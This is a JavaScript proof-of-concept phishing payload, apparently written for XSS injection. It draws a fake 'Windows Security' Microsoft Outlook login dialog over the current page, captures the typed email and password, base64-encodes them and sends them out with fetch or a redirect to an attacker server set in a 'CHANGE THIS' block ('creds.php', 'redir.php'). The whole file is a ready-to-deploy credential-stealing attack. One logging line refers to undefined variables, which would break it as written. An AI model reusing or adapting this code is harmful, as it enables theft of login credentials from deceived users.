function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  // [CASE] RUN (PAYLOAD) ONCE ENABLED AND COOKIE NOT SET => SET RUNONCE COOKIE AND EXECUTE PAYLOAD
  if ((runOnce) && !(/^(.*;)?\s*winPhi\s*=\s*[^;]/.test(document.cookie))) {
    setCookie('winPhi', 'true', '/', 525600, '');
    displayLogMsg('RUNONCE COOKIE SET');
    return;
  }
  // [CASE] RUN (PAYLOAD) ONCE NOT ENABLED => EXECUTE PAYLOAD
  if (!runOnce) {
    return;
  }
}
function setCookie(inputCookieName, inputCookieValue, inputCookiePath, inputCookieExpiryMinutes, inputCookiePostfix) {
  const cookieExpiry = new Date(+ new Date() + inputCookieExpiryMinutes * 60 * 1000);
  document.cookie = inputCookieName + '=' + inputCookieValue + '; path=' + inputCookiePath + '; expires=' + cookieExpiry.toUTCString() + ';' + inputCookiePostfix;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // PLACE WINDOWS LOGIN HTML ON TOP OF CURRENT PAGE
  addHtmlToCurrPage();
}
function addHtmlToCurrPage() {
  const phishDiv = document.createElement('div');
  phishDiv.innerHTML = windowsPhishHtml;
  document.getElementsByTagName('body')[0].appendChild(phishDiv);
  displayLogMsg('ADDED WINDOWS PHISH LOGIN HTML');
  // ADD EVENTLISTENER
  //   MONITOR PRESSING OF ENTER KEY EVENT
  document.getElementById('password').addEventListener('keyup', event => {
    if(event.key !== 'Enter') {
      return;
    }
    document.getElementById('okbutton').click();
    event.preventDefault();
  });
  //   MONITOR CLICK EVENTS ON CANCEL AND OK BUTTONS
  document.addEventListener("click", event => {
    if ((event.target.id === "okbutton") || (event.target.id === "cancelbutton")) {
      submitLoginForm();
    }
  });
  displayLogMsg('ADDED EVENT LISTENERS');
  // CHANGE ADDRESS BAR URI BY NAVIGATING TO DIFFERENT URI AND DISABLE BACK BUTTON
  window.location.href = window.location.href.split('?')[0];
}
async function submitLoginForm() {
  const usernameB64 = btoa(document.getElementById('username').value);
  const passwordB64 = btoa(document.getElementById('password').value);
  const redirectUri = window.location.protocol + '//' + window.location.hostname + window.location.pathname;
  displayLogMsg('PHISHED WINDOWS CREDENTIALS:\n   Username: ' + username + '\n   Password: ' + password);
  // [CASE] SERVER-SIDE REDIRECT REQUIRED
  if (serverRedirect) {
    document.location = attVpsPath + attVpsPathinfoRedirect + '?user=' + usernameB64 + '&pass=' + passwordB64 + '&redir=' + redirectUri;
  }
  // [CASE] SERVER-SIDE REDIRECT NOT REQUIRED
  else {
    await this.getUri(attVpsPath + attVpsPathinfoExfilCreds + '?user=' + usernameB64 + '&pass=' + passwordB64);
    window.open(redirectUri, '_self');
  }
}
async function getUri(inputUri) {
  return await fetch(inputUri, {mode: 'no-cors'});
}
// HARDCODED VALUES
const windowsPhishHtml = `
<style>
  .button73 {
    width: 190px;
    height: 30px;
    background-color: #A9A9A9;
    border: none;
    color: black;
    text-align: center;
    text-decoration: none;
    display: inline-block;
    font-size: 14px;
    margin: 4px 2px;
    cursor: pointer;
  }
  .textbox73 {
    height: 26px;
    background-color: #E5E5E5;
    color: black;
    text-indent: 5px;
    border: 1px solid black;
  }
  .textbox73:focus {
    background-color: white;
    border: 1px solid #0080FF;
    box-shadow: none;
    outline: none;
  }
  .checkbox73 input {
    display: none;
  }
  .checkbox73 .checkmark73 {
    position: relative;
    display: inline-block;
    margin-left: 4px;
    margin-top: 4px;
    height: 14px;
    width: 14px;
    background-color: #E5E5E5;
    border: 2px solid black;
  }
  .checkbox73 .checkmark73:after {
    content: "";
    position: absolute;
    display: none;
    left: 4px;
    top: 0px;
    width: 5px;
    height: 8px;
    border: solid black;
    border-width: 0 2px 2px 0;
    transform: rotate(45deg);
  }
  .checkbox73 input:checked ~ .checkmark73:after {
    display: block;
  }
</style>
<div id="bg" style="position: fixed; z-index: 100; width: 100%; height: 100%; background-color: #000000; opacity: 0.6; top: 0; left: 0; margin: 0;">
</div>
<div id="credsform" style="position: fixed; z-index: 101; top: 30%; left: 50%; transform: translate(-50%); width: 420px; height: 300px; padding: 0px; background-color: #D2D2D2; border:1px solid black; font-family: Calibri, sans-serif; font-size: 12px;">
  <p style="color: #333333; line-height: 1.166; margin-left: 12px; margin-top: 8px; font-size: 10px; user-select: none;">Windows Security</p>
  <p style="color: #333333; line-height: 1.166; margin-left: 12px; margin-top: 14px; font-size: 18px; user-select: none;">Microsoft Outlook</p>
  <p style="color: #333333; line-height: 1.166; margin-left: 12px; margin-top: 18px; font-size: 12px; user-select: none;">Connecting to outlook.office365.com</p>
  <form onsubmit="return false;">
    <p style="margin-left: 12px; margin-top: 16px;"><input class="textbox73" type="text" name="username" id="username" placeholder="Email address" size="32" autofocus></p>
    <p style="margin-left: 12px; margin-top: 10px;"><input class="textbox73" type="password" name="password" id="password" placeholder="Password" size="32"></p>
    <p style="margin-left: 8px; margin-top: 14px; user-select: none;"><label class="checkbox73"><input type="checkbox" name="checkbox" id="checkbox"><span class="checkmark73"></span></label><label style="color: #333333; line-height: 1.166; margin-left: 6px; font-size: 12px; vertical-align: super;">Remember my credentials</label></p>
    <p style="margin-left: 12px; margin-top: 30px;"><input class="button73" type="button" name="okbutton" id="okbutton" value="OK"><input class="button73" type="button" name="cancelbutton" id="cancelbutton" value="Cancel"></p>
  </form>
</div>
`;
// >>>>> !!! CHANGE THIS !!! >>>>>
const attVpsPath = 'https://192.168.8.24/PATH/';   // PUT TRAILING SLASH
const attVpsPathinfoRedirect = 'redir.php';
const attVpsPathinfoExfilCreds = 'creds.php';
const serverRedirect = false;
const runOnce = true;
// <<<<< <<<<< <<<<< <<<<< <<<<<
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
